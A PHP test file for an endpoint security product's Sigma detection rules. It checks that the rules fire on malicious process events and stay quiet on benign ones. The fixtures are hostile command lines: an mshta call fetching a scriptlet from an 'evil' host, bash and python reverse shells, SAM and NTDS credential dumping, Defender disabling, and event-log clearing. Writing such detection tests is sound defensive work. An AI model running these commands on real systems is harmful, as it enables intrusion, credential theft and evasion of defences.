<?php
/**
 * Task 8 — Endpoint Security detection content (loads the real builtin rules).
 *
 * Each new endpoint Sigma rule must fire on a representative malicious process
 * event and stay quiet on a benign one (false-positive guard). This also
 * validates that the YAML parses and the regexes compile.
 */
declare(strict_types=1);

use Spectranox\Modules\Detection\RuleTester;

$dir = __DIR__ . '/../data_detections/builtin/';
$load = fn(string $f): string => (string)file_get_contents($dir . $f);
$fires = function (string $yaml, array $ev): bool {
    $r = RuleTester::evaluate($yaml, $ev);
    return (bool)($r['matched'] ?? false);
};

return [
    'lolbin_proxy_execution' => function () use ($load, $fires): void {
        if (!function_exists('mb_strtolower')) return;
        $y = $load('lolbin_proxy_execution.yml');
        assertTrue($fires($y, ['category' => 'process', 'process_name' => 'mshta.exe', 'command_line' => 'mshta.exe javascript:a=GetObject("script:http://evil/x.sct")']), 'mshta javascript fires');
        assertTrue($fires($y, ['category' => 'process', 'process_name' => 'wmic.exe', 'command_line' => 'wmic process call create "calc.exe"']), 'wmic process call create fires');
        assertTrue(!$fires($y, ['category' => 'process', 'process_name' => 'rundll32.exe', 'command_line' => 'rundll32.exe shell32.dll,Control_RunDLL desk.cpl']), 'benign rundll32 cpl does not fire');
    },
    'persistence_scheduled_task' => function () use ($load, $fires): void {
        if (!function_exists('mb_strtolower')) return;
        $y = $load('persistence_scheduled_task.yml');
        assertTrue($fires($y, ['category' => 'process', 'command_line' => 'schtasks /create /sc minute /mo 5 /tr "powershell -enc AAAA" /tn Updater']), 'schtasks launching powershell fires');
        assertTrue(!$fires($y, ['category' => 'process', 'command_line' => 'schtasks /create /tn NightlyBackup /tr "C:\\app\\backup.exe" /sc daily']), 'benign backup task does not fire');
        assertTrue(!$fires($y, ['category' => 'process', 'command_line' => 'schtasks /query /tn Updater']), 'query does not fire');
    },
    'defense_evasion_disable_tools' => function () use ($load, $fires): void {
        if (!function_exists('mb_strtolower')) return;
        $y = $load('defense_evasion_disable_tools.yml');
        assertTrue($fires($y, ['category' => 'process', 'command_line' => 'powershell Set-MpPreference -DisableRealtimeMonitoring $true']), 'defender disable fires');
        assertTrue($fires($y, ['category' => 'process', 'command_line' => 'wevtutil cl Security']), 'clear event log fires');
        assertTrue(!$fires($y, ['category' => 'process', 'command_line' => 'powershell Get-MpComputerStatus']), 'benign defender query does not fire');
    },
    'credential_dump_registry_hive' => function () use ($load, $fires): void {
        if (!function_exists('mb_strtolower')) return;
        $y = $load('credential_dump_registry_hive.yml');
        assertTrue($fires($y, ['category' => 'process', 'command_line' => 'reg save hklm\\sam C:\\temp\\sam.save']), 'reg save SAM fires');
        assertTrue($fires($y, ['category' => 'process', 'command_line' => 'ntdsutil "ac i ntds" ifm "create full c:\\temp\\ad"']), 'ntdsutil ifm fires');
        assertTrue(!$fires($y, ['category' => 'process', 'command_line' => 'reg query hklm\\software\\microsoft\\windows']), 'reg query does not fire');
    },
    'linux_reverse_shell' => function () use ($load, $fires): void {
        if (!function_exists('mb_strtolower')) return;
        $y = $load('linux_reverse_shell.yml');
        assertTrue($fires($y, ['product' => 'linux', 'category' => 'process', 'command_line' => 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1']), 'bash /dev/tcp reverse shell fires');
        assertTrue($fires($y, ['product' => 'linux', 'category' => 'process', 'command_line' => 'python3 -c "import socket,pty;s=socket.socket();s.connect((\'10.0.0.1\',4444));pty.spawn(\'/bin/sh\')"']), 'python pty reverse shell fires');
        assertTrue(!$fires($y, ['product' => 'linux', 'category' => 'process', 'command_line' => 'bash -c "ls -la /var/log"']), 'benign bash does not fire');
    },

    // Engine fix: "1 of them" / "N of them" quantified conditions (Sigma standard).
    // Previously unsupported, which silently disabled every rule using "1 of them".
    'sigma_quantified_conditions' => function () use ($fires): void {
        if (!function_exists('mb_strtolower')) return;
        $rule = function (string $cond): string {
            return "title: q\nlogsource:\n  category: process\ndetection:\n  a:\n    command_line|contains: alpha\n  b:\n    command_line|contains: bravo\n  c:\n    command_line|contains: charlie\n  condition: $cond\n";
        };
        $ev1 = ['category' => 'process', 'command_line' => 'alpha only'];          // 1 selection matches
        $ev2 = ['category' => 'process', 'command_line' => 'alpha and bravo'];     // 2 selections match
        $ev3 = ['category' => 'process', 'command_line' => 'alpha bravo charlie']; // all 3 match
        // "1 of them" == any
        assertTrue($fires($rule('1 of them'), $ev1), '1 of them fires on a single match');
        // "2 of them" needs two
        assertTrue(!$fires($rule('2 of them'), $ev1), '2 of them does not fire on one match');
        assertTrue($fires($rule('2 of them'), $ev2), '2 of them fires on two matches');
        // any / all regression guard
        assertTrue($fires($rule('any of them'), $ev1), 'any of them still works');
        assertTrue(!$fires($rule('all of them'), $ev2), 'all of them needs every selection');
        assertTrue($fires($rule('all of them'), $ev3), 'all of them fires when all match');
    },
];
